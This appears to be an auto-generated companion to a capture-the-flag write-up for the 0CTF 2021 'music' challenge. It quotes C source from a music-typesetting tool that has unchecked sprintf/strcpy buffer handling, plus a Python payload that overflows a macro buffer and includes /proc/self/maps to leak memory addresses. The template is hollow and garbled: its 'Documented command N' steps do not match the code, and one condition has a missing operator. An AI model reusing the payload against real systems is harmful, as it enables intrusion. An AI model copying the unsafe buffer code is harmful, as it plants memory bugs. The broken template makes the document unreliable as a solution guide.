# music

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-AED7373ACBB9FC17`
> Repository: perfectblue/ctf-writeups
> Original path: 2021/0ctf-2021-quals/music/README.md
> Source: https://github.com/perfectblue/ctf-writeups/blob/db9b964bf35c210567ea508383e91a9c423adaee/2021/0ctf-2021-quals/music/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** 2021
**Difficulty:** 

## Description

Public 2021 write-up for music.

## Concept

Reproduce the documented solution for music and recover the flag.

## Objective

Reproduce the documented solution for music and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

file

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```cpp
Local void expandThisMacro(struct LOC_getNextMusWord *LINK)
{
  Char playtag[11];
  short playID;
  Char w[256];
  Char STR1[72];
  Char STR2[42];
  Char STR3[68];
  Char STR4[54];
  Char STR5[256], STR7[256];

  macroInit();
  if (strlen(LINK->note) == 1)
    error("Can't terminate a macro that has not been started", print);
  playID = identifyMacro(LINK->note);
  toString(playtag, playID);
/* p2c: mtxline.pas, line 317:
 * Note: Possible string truncation in assignment [145] */
  if (playID  99) {
    sprintf(STR2, "Macro ID %s is not in range 1..99", playtag);
    error(STR2, print);
  }
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```cpp
Static short identifyMacro(Char *s_)
{
  Char s[256];
  short k;

  strcpy(s, s_);
  predelete(s, 2);
  getNum(s, &k);
  return k;
}
```

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

```cpp
if (debugMode()) {
	printf("Inserting macro %s text \"%s\"\n",
	       playtag, macro_text[playID-1]);
	printf("Buffer before insert: %s\n", LINK->buf);
      }
      sprintf(LINK->buf, "%s%s",
	      macro_text[playID-1], strcpy(STR5, LINK->buf));
      return;
```

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

```cpp
do {
    GetNextWord(w, LINK->buf, blank, dummy);
    if (*w == '\0') {
      sprintf(STR1,
	"Macro definition %s should be terminated on the same input line",
	playtag);
      error(STR1, print);
    }
    if (!strcmp(w, "M")) {
      if (debugMode())
	printf("Macro %s is: %s\n", playtag, macro_text[playID-1]);
      break;
    }
    if (w[0] == 'M' && strlen(w) > 1) {
      if (w[1] != 'P' || identifyMacro(w) == playID) {
	sprintf(STR7, "%s not allowed inside macro definition %s", w, playtag);
	error(STR7, print);
      }
    }
    sprintf(macro_text[playID-1] + strlen(macro_text[playID-1]), "%s ", w); // < it's not just %s it's %s + " "
```

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

```py
data ="L"* 0xb0

payload = """
ENABLE: debugMode
ENABLE: beVerbose
ENABLE: ignoreErrors
ENABLE: expandMacro
Style: Woodwind Violins
Violins: Voices Violini; Clefs G
Woodwind: Voices FlObCl; Clefs G
Flats: 1
meter: C

MS241 %s M

INCLUDE:/proc/self/maps
""" % ((data))

upload(10,payload)

gen(10)
```

### exploitation: Documented command 6

Run the documented command 6 and inspect its output.

```cpp
Static void addStyle(Char *S)
{
  style_index0 sn;
  Char STR1[256];

  sn = findStyle(NextWord(STR1, S, colon_, dummy));
  if (sn > 0) {
    strcpy(known_style[sn-1], S);
    return;
  }
  if (known_styles < max_styles) {
    known_styles++;
    strcpy(known_style[known_styles-1], S);
  } else
    error("Can't add another style - table full", print);
}
```

## Source

- Repository: `perfectblue/ctf-writeups`
- Path: `2021/0ctf-2021-quals/music/README.md`
- Commit: `db9b964bf35c210567ea508383e91a9c423adaee`
- URL: https://github.com/perfectblue/ctf-writeups/blob/db9b964bf35c210567ea508383e91a9c423adaee/2021/0ctf-2021-quals/music/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
